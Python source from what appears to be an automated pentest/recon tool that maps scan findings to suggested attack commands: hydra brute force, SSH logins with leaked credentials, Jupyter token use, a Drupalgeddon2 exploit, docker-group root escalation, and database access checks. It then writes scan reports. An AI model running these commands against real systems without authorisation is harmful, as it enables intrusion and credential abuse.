                command=f"curl -s {url}  # Investigate exposed dev tool",
                confidence="Medium",
                priority=0,
            ))

    # --- CVE findings with RCE indicators → suggest exploit ---
    rce_keywords = ("rce", "remote code exec", "code execution", "command injection",
                    "arbitrary code", "arbitrary command", "deserialization",
                    "template injection", "ssti", "prototype pollution")
    for f in findings:
        if not f.cve:
            continue
        desc_lower = f.description.lower()
        if any(kw in desc_lower for kw in rce_keywords):
            paths.append(_AttackPath(
                category="Execution",
                title=f"CVE Exploit: {f.cve} — {f.title[:80]}",
                command=f"searchsploit -x {f.cve}  # {f.description[:60]}",
                confidence="High" if f.severity in (Severity.CRITICAL, Severity.HIGH) else "Medium",
                priority=0,
            ))

    # --- Leaked credentials → direct login attempts ---
    cred_findings = [f for f in findings if any(
        kw in f.title.lower() for kw in ("credential", "leaked", "token", "password", "api key", "secret")
    )]
    for f in cred_findings:
        # Try to extract username/password from evidence
        user_match = re.search(r"user(?:name)?[:\s]+(\S+)", f.evidence, re.IGNORECASE)
        pass_match = re.search(r"pass(?:word)?[:\s]+(\S+)", f.evidence, re.IGNORECASE)
        token_match = re.search(r"token[:\s]+(\S+)", f.evidence, re.IGNORECASE)

        if user_match and pass_match:
            user = user_match.group(1).strip("'\"")
            passwd = pass_match.group(1).strip("'\"")
            if 22 in port_set:
                paths.append(_AttackPath(
                    category="Initial Access",
                    title=f"Leaked credentials: {user}",
                    command=f"ssh {user}@{target}  # Password: {passwd}",
                    confidence="High",
                    priority=0,
                ))
            # Try HTTP auth if web port found
            for wp in port_set:
                if wp in KNOWN_WEB_PORTS:
                    scheme = "https" if wp in (443, 8443) else "http"
                    url = f"{scheme}://{hostname}" if wp in (80, 443) else f"{scheme}://{hostname}:{wp}"
                    paths.append(_AttackPath(
                        category="Initial Access",
                        title=f"Leaked credentials: {user}",
                        command=f"curl -u {user}:{passwd} {url}",
                        confidence="High",
                        priority=0,
                    ))
                    break
        elif token_match:
            token = token_match.group(1).strip("'\"")
            # Jupyter token
            for wp in port_set:
                if wp in (8888, 8889, 9999):
                    paths.append(_AttackPath(
                        category="Initial Access",
                        title=f"Jupyter token found",
                        command=f"curl -s http://{target}:{wp}/api/contents?token={token}",
                        confidence="High",
                        priority=0,
                    ))

    # ==================================================================
    # PRIORITY 1: Auth Bypass / Credential Exposure (HIGH)
    # ==================================================================

    # --- SSH with password auth → hydra ---
    ssh_services = [s for s in services.values() if "ssh" in s.service.lower()]
    if ssh_services:
        ssh_tech = next((t for t in techs if "openssh" in t.name.lower() or "ssh" in t.name.lower()), None)
        ssh_ver = f" {ssh_tech.version}" if ssh_tech and ssh_tech.version else ""
        paths.append(_AttackPath(
            category="Initial Access",
            title=f"SSH{ssh_ver} — brute-force credentials",
            command=f"hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://{target}",
            confidence="Medium",
            priority=1,
        ))
        # If we have usernames from findings, use them
        user_findings = [f for f in findings if "user" in f.title.lower() and "enum" in f.title.lower()]
        if user_findings:
            paths.append(_AttackPath(
                category="Initial Access",
                title="SSH — targeted brute-force with found usernames",
                command=f"hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ssh://{target}",
                confidence="Medium",
                priority=1,
            ))

    # --- Internal services → SSH tunneling ---
    internal_findings = [f for f in findings if "internal" in f.title.lower() or "127.0.0.1" in f.evidence]
    for f in internal_findings:
        # Extract port from evidence
        port_match = re.search(r"127\.0\.0\.1:(\d+)", f.evidence)
        if port_match:
            rport = port_match.group(1)
            # Choose a local port
            lport = int(rport) + 30000
            paths.append(_AttackPath(
                category="Lateral Movement",
                title=f"Tunnel to internal service on port {rport}",
                command=f"ssh -L {lport}:127.0.0.1:{rport} user@{target}",
                confidence="Medium",
                priority=1,
            ))

    # --- Vhost findings → probe and brute-force ---
    vhost_auth_findings = [f for f in findings if "vhost auth" in f.title.lower()]
    for vf in vhost_auth_findings[:3]:
        _vh_match = re.search(r"Vhost auth required:\s*([^\s(]+)", vf.title)
        if _vh_match:
            _vhost = _vh_match.group(1).strip()
            paths.append(_AttackPath(
                category="Initial Access",
                title=f"Auth-protected vhost: {_vhost}",
                command=f"hydra -L users.txt -P /usr/share/wordlists/rockyou.txt http://{_vhost} http-get",
                confidence="Medium",
                priority=1,
            ))

    # --- Database services → direct access ---
    db_ports = {3306: "mysql", 5432: "psql", 1433: "mssql", 6379: "redis-cli", 27017: "mongosh"}
    for dp, tool in db_ports.items():
        if dp in port_set:
            if tool == "mysql":
                paths.append(_AttackPath(
                    category="Initial Access",
                    title="MySQL — try default/weak credentials",
                    command=f"mysql -h {target} -u root -p  # Try: root:(none), root:root",
                    confidence="Medium",
                    priority=1,
                ))
            elif tool == "psql":
                paths.append(_AttackPath(
                    category="Initial Access",
                    title="PostgreSQL — try default credentials",
                    command=f"psql -h {target} -U postgres  # Try: postgres:postgres",
                    confidence="Medium",
                    priority=1,
                ))
            elif tool == "mssql":
                paths.append(_AttackPath(
                    category="Initial Access",
                    title="MSSQL — try Impacket login",
                    command=f"impacket-mssqlclient admin@{target}",
                    confidence="Medium",
                    priority=1,
                ))
            elif tool == "redis-cli":
                paths.append(_AttackPath(
                    category="Initial Access",
                    title="Redis — unauthenticated access check",
                    command=f"redis-cli -h {target} INFO  # Check for unauth access",
                    confidence="Medium",
                    priority=1,
                ))
            elif tool == "mongosh":
                paths.append(_AttackPath(
                    category="Initial Access",
                    title="MongoDB — unauthenticated access check",
                    command=f"mongosh mongodb://{target}  # Check for unauth access",
                    confidence="Medium",
                    priority=1,
                ))

    # ==================================================================
    # PRIORITY 2: Lateral Movement (MEDIUM)
    # ==================================================================

    # --- SMB ---
    if port_set.intersection({139, 445}):
        paths.append(_AttackPath(
            category="Lateral Movement",
            title="SMB — enumerate shares and users",
            command=f"smbclient -L //{target}/ -N && smbmap -H {target}",
            confidence="Medium",
            priority=2,
        ))

    # --- NFS ---
    if 2049 in port_set:
        paths.append(_AttackPath(
            category="Lateral Movement",
            title="NFS — mount and inspect shares",
            command=f"showmount -e {target} && mount -t nfs {target}:/ /mnt/nfs",
            confidence="Medium",
            priority=2,
        ))

    # --- FTP ---
    if 21 in port_set:
        paths.append(_AttackPath(
            category="Initial Access",
            title="FTP — anonymous login + brute-force",
            command=f"ftp {target}  # Try anonymous:anonymous, then hydra",
            confidence="Medium",
            priority=2,
        ))

    # --- Kerberos ---
    if 88 in port_set:
        paths.append(_AttackPath(
            category="Lateral Movement",
            title="Kerberos — user enumeration",
            command=f"kerbrute userenum --domain corp.local --dc {target} /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt",
            confidence="Low",
            priority=2,
        ))

    # --- LDAP ---
    if port_set.intersection({389, 636}):
        paths.append(_AttackPath(
            category="Lateral Movement",
            title="LDAP — enumerate directory",
            command=f"ldapsearch -x -H ldap://{target} -b '' -s base namingContexts",
            confidence="Low",
            priority=2,
        ))

    # ==================================================================
    # PRIORITY 3: Privilege Escalation
    # ==================================================================

    # --- SUID binary findings → GTFOBins exploitation ---
    suid_findings = [f for f in findings if "suid" in f.title.lower()]
    for f in suid_findings:
        for binary, gtfobin_cmd in _GTFOBINS_SUID.items():
            if binary in f.evidence.lower() or binary in f.title.lower():
                paths.append(_AttackPath(
                    category="Privilege Escalation",
                    title=f"SUID {binary} — GTFOBins exploitation",
                    command=gtfobin_cmd,
                    confidence="High",
                    priority=3,
                ))

    # --- Docker group membership ---
    docker_findings = [f for f in findings if "docker" in f.title.lower() and "group" in f.title.lower()]
    for f in docker_findings:
        paths.append(_AttackPath(
            category="Privilege Escalation",
            title="Docker group — root via container",
            command="docker run -v /:/host -it alpine chroot /host /bin/bash",
            confidence="High",
            priority=3,
        ))

    # --- Cron job findings ---
    cron_findings = [f for f in findings if "cron" in f.title.lower()]
    for f in cron_findings:
        paths.append(_AttackPath(
            category="Privilege Escalation",
            title="Cron jobs — check for writable scripts",
            command="cat /etc/crontab && ls -la /etc/cron.*  # Look for writable scripts",
            confidence="Low",
            priority=3,
        ))

    # --- Writable sensitive directories ---
    writable_findings = [f for f in findings if "writable" in f.title.lower()]
    for f in writable_findings:
        paths.append(_AttackPath(
            category="Privilege Escalation",
            title=f.title,
            command=f.evidence[:200] if f.evidence else "Check writable directories for privilege escalation",
            confidence="Medium",
            priority=3,
        ))

    # --- CVE findings → searchsploit lookup ---
    cve_findings = [f for f in findings if f.cve and f.module != "web_devtools"]
    for f in cve_findings[:5]:  # Limit to top 5 CVEs
        # Skip if already handled as RCE above
        desc_lower = f.description.lower()
        if any(kw in desc_lower for kw in rce_keywords):
            continue
        paths.append(_AttackPath(
            category="Execution",
            title=f"CVE: {f.cve} — {f.title[:80]}",
            command=f"searchsploit {f.cve}  # {f.description[:60]}",
            confidence="High" if f.severity in (Severity.CRITICAL, Severity.HIGH) else "Medium",
            priority=3,
        ))

    # ==================================================================
    # PRIORITY 4: Info Gathering (LOW)
    # ==================================================================

    # --- Web enumeration ---
    web_ports_found = []
    for p in port_set:
        if p in KNOWN_WEB_PORTS:
            web_ports_found.append(p)
        elif p in services and "http" in services[p].service.lower():
            web_ports_found.append(p)
    for wp in web_ports_found[:1]:
        scheme = "https" if wp in (443, 8443, 4443) else "http"
        if (scheme == "http" and wp == 80) or (scheme == "https" and wp == 443):
            url = f"{scheme}://{hostname}"
        else:
            url = f"{scheme}://{hostname}:{wp}"
        paths.append(_AttackPath(
            category="Initial Access",
            title="Web — directory fuzzing",
            command=f"feroxbuster -u {url} -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt",
            confidence="Low",
            priority=4,
        ))

    # --- Vulnerable tech → searchsploit ---
    vulnerable_techs_data = [t for t in techs if t.is_vulnerable]
    for vtech in vulnerable_techs_data:
        paths.append(_AttackPath(
            category="Initial Access",
            title=f"Vulnerable: {vtech.name} {vtech.version}",
            command=f"searchsploit {vtech.name} {vtech.version}",
            confidence="Medium",
            priority=4,
        ))

    # --- Tech-specific attacks ---
    for wp in web_ports_found:
        scheme = "https" if wp in (443, 8443, 4443) else "http"
        if (scheme == "http" and wp == 80) or (scheme == "https" and wp == 443):
            url = f"{scheme}://{hostname}"
        else:
            url = f"{scheme}://{hostname}:{wp}"

        port_techs = [t for t in techs if t.port == wp]

        if any(t.name.lower() == "wordpress" for t in port_techs):
            paths.append(_AttackPath(
                category="Initial Access",
                title="WordPress — comprehensive scan",
                command=f"wpscan --url {url} --enumerate u,p,t --passwords /usr/share/wordlists/rockyou.txt",
                confidence="Medium",
                priority=4,
            ))

        if any(t.name.lower() == "drupal" for t in port_techs):
            paths.append(_AttackPath(
                category="Execution",
                title="Drupal — Drupalgeddon2 RCE",
                command=f"python3 drupa7-CVE-2018-7600.py {url}",
                confidence="Medium",
                priority=4,
            ))

        if any("spring" in t.name.lower() for t in port_techs):
            paths.append(_AttackPath(
                category="Initial Access",
                title="Spring Boot — actuator env leak",
                command=f"curl {url}/actuator/env  # Spring Boot actuator",
                confidence="Medium",
                priority=4,
            ))

        break  # One set of tech-specific commands is enough

    # Sort by priority, then by confidence
    confidence_order = {"High": 0, "Medium": 1, "Low": 2}
    paths.sort(key=lambda p: (p.priority, confidence_order.get(p.confidence, 3)))

    return paths


def _generate_attack_paths(state: ScanState) -> list[str]:
    """Generate context-aware attack path suggestions based on the scan state.

    Uses the new finding-driven approach that groups suggestions by
    MITRE-like categories (Initial Access, Execution, Lateral Movement,
    Privilege Escalation) and generates specific commands for each finding.

    Falls back to the legacy service-based approach if no findings exist.

    Parameters
    ----------
    state:
        The completed :class:`ScanState`.

    Returns
    -------
    list[str]
        Ordered list of attack command suggestions, formatted with
        category labels and confidence indicators.
    """
    target = state.target
    hostname = state.primary_hostname or target

    # Use finding-driven approach if we have findings
    if state.all_findings:
        paths = _generate_finding_driven_attack_paths(
            findings=state.all_findings,
            services=state.services,
            techs=state.detected_techs,
            target=target,
            hostname=hostname,
        )
        if paths:
            # Format paths as display strings
            commands: list[str] = []
            current_category = ""
            for path in paths[:25]:
                if path.category != current_category:
                    current_category = path.category
                    commands.append(f"# ── {current_category} ──")
                conf_tag = f"[{path.confidence}]" if path.confidence != "Medium" else ""
                commands.append(
                    f"{conf_tag} {path.command}  # {path.title}"
                    if conf_tag else
                    f"{path.command}  # {path.title}"
                )
            return commands

    # Fallback: legacy service-based approach (minimal)
    commands = []
    port_set = set(state.open_ports)

    if 22 in port_set:
        commands.append(f"hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://{target}")
    if port_set.intersection({139, 445}):
        commands.append(f"smbclient -L //{target}/ -N")
    if 21 in port_set:
        commands.append(f"ftp {target}  # Try anonymous:anonymous")

    return commands


def _collect_output_files(state: ScanState) -> list[str]:
    """Collect all output file paths from module results.

    Returns
    -------
    list[str]
        Stringified paths to output files produced by each module.
    """
    files: list[str] = []
    for result in state.module_results:
        if result.output_file:
            files.append(str(result.output_file))
    return sorted(files)


# ---------------------------------------------------------------------------
# Public API
# ---------------------------------------------------------------------------


async def generate_reports(
    state: ScanState,
    output_dir: Path,
    html: bool = False,
    json_output: bool = True,
) -> dict[str, Path]:
    """Generate all report formats from a completed scan.

    Creates the following files inside *output_dir*:

    * ``00_SUMMARY.md``   — always generated.
    * ``00_SUMMARY.html`` — generated when *html* is ``True``.
    * ``00_findings.json`` — generated when *json_output* is ``True``.

    Parameters
    ----------
    state:
        The completed :class:`ScanState` with all findings and results.
    output_dir:
        Directory where report files will be written.  Created if needed.
    html:
        Whether to also produce an HTML report.
    json_output:
        Whether to produce the JSON findings export.  Defaults to ``True``.

    Returns
    -------
    dict[str, Path]
        Mapping of format name (``"markdown"``, ``"html"``, ``"json"``)
        to the :class:`Path` of the generated file.

    Raises
    ------
    OSError
        If the output directory cannot be created or a file cannot be written.
    """
    output_dir.mkdir(parents=True, exist_ok=True)
    generated: dict[str, Path] = {}

    # --- Markdown ---
    try:
        md_path = output_dir / _MD_FILENAME
        md_content = _build_markdown(state)
        async with aiofiles.open(md_path, mode="w", encoding="utf-8") as f:
            await f.write(md_content)
        generated["markdown"] = md_path
        logger.info("Markdown report written to %s", md_path)
    except OSError:
        logger.exception("Failed to write Markdown report")
        raise

    # --- HTML ---
    if html:
        try:
            html_path = output_dir / _HTML_FILENAME
            html_content = _build_html(state)
            async with aiofiles.open(html_path, mode="w", encoding="utf-8") as f:
                await f.write(html_content)
            generated["html"] = html_path
            logger.info("HTML report written to %s", html_path)
        except OSError:
            logger.exception("Failed to write HTML report")
            raise

    # --- JSON ---
    if json_output:
        try:
            json_path = output_dir / _JSON_FILENAME
            json_content = _build_json(state)
            async with aiofiles.open(json_path, mode="w", encoding="utf-8") as f:
                await f.write(json_content)
            generated["json"] = json_path
            logger.info("JSON report written to %s", json_path)
        except OSError:
            logger.exception("Failed to write JSON report")
            raise

    return generated
